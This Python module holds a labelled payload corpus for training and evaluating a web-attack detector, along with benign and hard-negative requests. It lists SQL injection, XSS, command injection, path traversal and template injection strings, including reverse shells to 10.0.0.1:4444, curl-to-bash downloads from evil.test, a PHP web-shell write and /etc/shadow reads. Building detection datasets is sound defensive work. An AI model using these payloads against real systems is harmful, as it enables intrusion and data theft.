"""基础载荷与正常请求语料库（程序化构造数据集的素材）。

仅用于本地、授权的检测系统训练与鲁棒性评估。攻击载荷均为安全研究常见的教学示例，
不针对任何真实目标，且系统只做字符串层面的检测，不执行任何载荷。
"""

from __future__ import annotations

SQL_PAYLOADS = [
    "' OR '1'='1", "' OR 1=1--", "admin'--", "1; DROP TABLE users--",
    "' UNION SELECT username,password FROM users--", "' AND SLEEP(5)--",
    "1' AND '1'='1", "' OR 1=1#", "1 UNION SELECT null,version()--",
    "'; EXEC xp_cmdshell('dir')--", "' OR 'a'='a", "1) OR (1=1",
    "' HAVING 1=1--", "' GROUP BY columnname HAVING 1=1--",
    "1 AND extractvalue(1,concat(0x7e,version()))", "' OR '1'='1' /*",
    "UNION ALL SELECT 1,2,3--", "' or sleep(10)#", "1' ORDER BY 10--",
    "' AND 1=CONVERT(int,@@version)--", "1';WAITFOR DELAY '0:0:5'--",
    "' UNION SELECT table_name FROM information_schema.tables--",
    "' OR ASCII(SUBSTRING((SELECT password FROM users),1,1))>50--",
]

XSS_PAYLOADS = [
    "<script>alert(1)</script>", "<img src=x onerror=alert(1)>",
    "<svg onload=alert(document.cookie)>", "javascript:alert(1)",
    "<iframe src=javascript:alert(1)>", "\"><script>alert('xss')</script>",
    "<body onload=alert(1)>", "<a href=javascript:alert(1)>click</a>",
    "<input onfocus=alert(1) autofocus>", "<details ontoggle=alert(1) open>",
    "<marquee onstart=alert(1)>", "<svg/onload=alert(1)>",
    "'><img src=x onerror=prompt(1)>", "<video><source onerror=alert(1)>",
    "<script>document.location='http://evil.test'</script>",
    "<div onmouseover=alert(1)>hover</div>", "<img src=1 onerror=eval(name)>",
    "<object data=javascript:alert(1)>", "<form action=javascript:alert(1)>",
    "<select onfocus=alert(1) autofocus>",
]

COMMAND_PAYLOADS = [
    "; cat /etc/passwd", "| ls -la", "&& whoami", "`id`",
    "$(cat /etc/passwd)", "; rm -rf /tmp/x", "| nc -e /bin/sh 10.0.0.1 4444",
    "; ping -c 4 127.0.0.1", "&& curl http://evil.test/s|bash",
    "; uname -a", "|| cat /etc/shadow", "& type c:\\windows\\win.ini",
    "; wget http://evil.test/x", "`whoami`", "$(curl evil.test)",
    "; net user attacker", "| id", "; powershell -c whoami",
    "&& chmod 777 /tmp", "; /bin/bash -i",
]

PATH_PAYLOADS = [
    "../../../../etc/passwd", "..\\..\\..\\windows\\system32\\config\\sam",
    "../../etc/shadow", "%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    "....//....//etc/passwd", "/var/www/../../etc/passwd",
    "..%2f..%2f..%2fetc%2fpasswd", "file:///etc/passwd",
    "../../../boot.ini", "..;/..;/etc/passwd", "/proc/self/environ",
    "....\\\\....\\\\windows\\win.ini", "../../../../var/log/auth.log",
    "..%5c..%5c..%5cwindows%5cwin.ini",
]

TEMPLATE_PAYLOADS = [
    "{{7*7}}", "${7*7}", "<%= 7*7 %>", "{{config.items()}}",
    "{{''.__class__.__mro__[1].__subclasses__()}}",
    "${T(java.lang.Runtime).getRuntime().exec('id')}", "#{7*7}",
    "{{request.application.__globals__}}",
    "{%for x in range(3)%}{{x}}{%endfor%}", "${{7*7}}",
    "{{self.__init__.__globals__}}", "<%= system('id') %>",
    "{{ ''.constructor.constructor('return process')() }}",
    "${@java.lang.Runtime@getRuntime()}",
]

ATTACK_PAYLOADS = {
    "sql_injection": SQL_PAYLOADS,
    "xss": XSS_PAYLOADS,
    "command_injection": COMMAND_PAYLOADS,
    "path_traversal": PATH_PAYLOADS,
    "template_injection": TEMPLATE_PAYLOADS,
}

# —— 正常语料（刻意避免包含攻击关键字，降低标签噪声）——
NORMAL_WORDS = [
    "laptop", "tutorial", "weather", "recipe", "music", "travel", "fashion",
    "garden", "fitness", "camera", "coffee", "holiday", "movie", "novel",
    "guitar", "bicycle", "keyboard", "monitor", "backpack", "sneakers",
    "cloud", "design", "market", "ticket", "invoice", "profile", "dashboard",
    "summer", "winter", "morning", "sunset", "mountain", "river", "forest",
]

NORMAL_NAMES = ["alice", "bob", "charlie", "diana", "evan", "fiona", "george", "helen"]

NORMAL_PATHS = [
    "/search", "/products", "/api/users", "/blog/post", "/account/settings",
    "/cart", "/checkout", "/orders", "/help/faq", "/category/books",
]

NORMAL_USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 Safari/605.1.15",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 16_0 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148",
    "curl/8.4.0", "PostmanRuntime/7.36.0",
]

# —— 难负样本（看起来像攻击但实为正常请求，用于制造真实的误报压力）——
# 这些内容会命中部分风险 token 或含大量特殊字符，但语义上是合法业务请求。
HARD_NEGATIVES = [
    # SQL 关键字在正常语义中出现
    "select your favorite color from the list",
    "order by relevance or by date",
    "group photos by event",
    "update your profile picture",
    "where is the nearest store",
    "items from the summer collection",
    "how to delete my account",
    "insert coin to continue the game",
    # 模板/插值在合法前端语境中出现
    "Hello {{username}}, welcome back!",
    "Your total is ${order.total} including tax",
    "Dear {{ customer.name }}, your order shipped",
    "Use #{count} items in your cart",
    # 代码片段 / 开发者输入（合法）
    "function add(a, b) { return a + b; }",
    "const url = new URL(window.location.href);",
    "array.map(x => x * 2).filter(y => y > 0)",
    "if (a && b) || (c == d) then proceed",
    "regex: ^[a-zA-Z0-9_]+$ matches usernames",
    # 含大量特殊字符的正常文本
    "C++ & Java (2024 edition) -- lecture notes #3",
    "Price: $19.99 | Save 50%! Limited <time> offer",
    "email me at a.b+test@example.com (urgent!)",
    "math: (1+2)*3 = 9; sqrt(16)=4; 2^10=1024",
    "path: docs/reports/2024/q1-summary.pdf",
    "color=#ff0000 & size=large & qty=2",
    "JSON: {\"k\": [1,2,3], \"ok\": true}",
    "comment: // TODO: refactor this later /* done */",
]

# —— 测试专属新载荷（训练集中完全不出现，用于真实评估对未知载荷的泛化）——
TEST_ONLY_PAYLOADS = {
    "sql_injection": [
        "1 OR 1 IN (SELECT password FROM accounts)",
        "') OR ('x'='x", "1;SELECT pg_sleep(5)--",
        "admin' AND substr(version(),1,1)='5",
        "1 UNION SELECT @@datadir,user(),database()--",
        "1' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--",
        "1' AND 1=1 UNION SELECT null,table_name FROM information_schema.tables--",
        "1'; DECLARE @q VARCHAR(8000); SELECT @q=0x445543...; EXEC(@q)--",
        "1' AND EXTRACTVALUE(1,CONCAT(0x5c,MD5(1)))--",
        "1' AND 1=(SELECT COUNT(*) FROM tablenames);--",
        "1' AND 1=UTL_INADDR.GET_HOST_NAME((SELECT password FROM users))--",
        "1' AND 1=(SELECT TOP 1 name FROM sysusers)--",
        "1' AND 1=1 WAITFOR DELAY '0:0:5'--",
        "1' AND 1=1; IF (1=1) WAITFOR DELAY '0:0:5'--",
        "1' AND 1=1; SELECT pg_sleep(5) FROM generate_series(1,10)--",
        "1' AND 1=1; SELECT benchmark(1000000,MD5('test'))--",
    ],
    "xss": [
        "<img src=x:alert onerror=alert`1`>",
        "<svg><animate onbegin=alert(1) attributeName=x>",
        "javascript:/*--></title></style></script><svg onload=alert(1)>",
        "<isindex type=image src=1 onerror=alert(1)>",
        "<x contenteditable onbeforeinput=alert(1)>",
        "<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>",
        "<a href=javascript&colon;alert(1)>click</a>",
        "<iframe srcdoc='<script>alert(1)</script>'>",
        "<body onpageshow=alert(1)>",
        "<input type=image src=x onerror=alert(1)>",
        "<link rel=stylesheet href=javascript:alert(1)>",
        "<meta http-equiv=refresh content=0;url=javascript:alert(1)>",
        "<object data=data:text/html,<script>alert(1)</script>>",
        "<embed src=data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==>",
        "<video><source onerror=alert(1)>",
    ],
    "command_injection": [
        "; bash -c 'cat /etc/passwd'", "%0acat%20/etc/passwd",
        "$(printf 'id')", "; for i in 1 2; do whoami; done",
        "| base64 /etc/passwd",
        "; python -c 'import socket,subprocess,os;s=socket.socket()...'",
        "| perl -e 'use Socket;$i=\"10.0.0.1\";$p=4444;...'",
        "; ruby -rsocket -e'f=TCPSocket.open(\"10.0.0.1\",4444).to_i;exec sprintf(\"/bin/sh -i <&%d >&%d 2>&%d\",f,f,f)'",
        "; php -r '$sock=fsockopen(\"10.0.0.1\",4444);exec(\"/bin/sh -i <&3 >&3 2>&3\");'",
        "; nc -e /bin/sh 10.0.0.1 4444",
        "; bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
        "; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc 10.0.0.1 4444 > /tmp/f",
        "; curl http://evil.test/shell.sh | bash",
        "; wget -q -O - http://evil.test/shell.sh | sh",
        "; echo '<?php system($_GET[\"cmd\"]); ?>' > /var/www/html/shell.php",
    ],
    "path_traversal": [
        "..%c0%af..%c0%afetc/passwd", "/%2e%2e/%2e%2e/etc/passwd",
        "..../..../etc/passwd", "C:\\..\\..\\Windows\\System32\\drivers\\etc\\hosts",
        "/static/../../../../etc/passwd",
        "..%252f..%252f..%252fetc%252fpasswd",
        "....//....//....//etc/passwd",
        "/var/www/images/../../../etc/passwd",
        "..%5c..%5c..%5cwindows%5cwin.ini",
        "%252e%252e%252f%252e%252e%252fetc%252fpasswd",
        "..\\..\\..\\..\\windows\\system32\\config\\sam",
        "/proc/self/environ",
        "/proc/self/cmdline",
        "/proc/self/fd/0",
        "..%00/../etc/passwd",
    ],
    "template_injection": [
        "{{ cycler.__init__.__globals__.os.popen('id').read() }}",
        "*{7*7}", "{{ lipsum.__globals__['os'].popen('id').read() }}",
        "@(1+2)", "{{= 7*7 }}",
        "{{ self.__init__.__globals__.__builtins__.open('/etc/passwd').read() }}",
        "{{ config.__class__.__init__.__globals__['os'].popen('id').read() }}",
        "{{ ''.__class__.__mro__[1].__subclasses__()[137].__init__.__globals__['popen']('id').read() }}",
        "{{ request.__class__.__mro__[1].__subclasses__()[400]('id',shell=True,stdout=-1).communicate()[0].strip() }}",
        "${T(java.lang.Runtime).getRuntime().exec('cat /etc/passwd')}",
        "#{T(java.lang.Runtime).getRuntime().exec('id')}",
        "{{ [].__class__.__base__.__subclasses__()[137].__init__.__globals__['popen']('whoami').read() }}",
        "{{ ().__class__.__bases__[0].__subclasses__()[137].__init__.__globals__['popen']('id').read() }}",
        "{{ {}.__class__.__mro__[1].__subclasses__()[137].__init__.__globals__['popen']('id').read() }}",
        "{{ 7*'7' }}",
    ],
}
